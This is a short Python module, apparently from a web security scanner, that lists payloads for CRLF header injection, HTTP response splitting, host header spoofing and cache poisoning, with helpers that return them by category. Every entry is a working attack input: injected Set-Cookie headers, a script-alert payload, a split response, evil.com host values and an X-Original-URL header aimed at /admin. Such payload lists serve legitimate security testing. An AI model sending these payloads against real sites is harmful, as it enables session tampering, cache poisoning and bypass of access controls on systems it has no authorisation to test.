"""Header Injection / CRLF Module - Payloads"""
from typing import List, Dict

PAYLOADS: Dict[str, List[str]] = {
    "crlf": [
        "%0d%0aX-Injected: true", "%0aX-Injected: true",
        "%0d%0aSet-Cookie: hacked=true",
        "%0d%0a%0d%0a<script>alert(1)</script>",
    ],
    "response_splitting": [
        "%0d%0aHTTP/1.1 200 OK%0d%0aContent-Type: text/html%0d%0a%0d%0a<h1>Hacked</h1>",
    ],
    "host_header": [
        "evil.com", "localhost", "127.0.0.1", "evil.com:80@trusted.com",
    ],
    "cache_poisoning": [
        "X-Forwarded-Host: evil.com", "X-Original-URL: /admin",
        "X-Forwarded-For: 127.0.0.1",
    ],
}

def get_all_payloads() -> List[str]:
    result = []
    for category in PAYLOADS.values():
        result.extend(category)
    return result

def get_category(category: str) -> List[str]:
    return PAYLOADS.get(category, [])

__all__ = ['PAYLOADS', 'get_all_payloads', 'get_category']
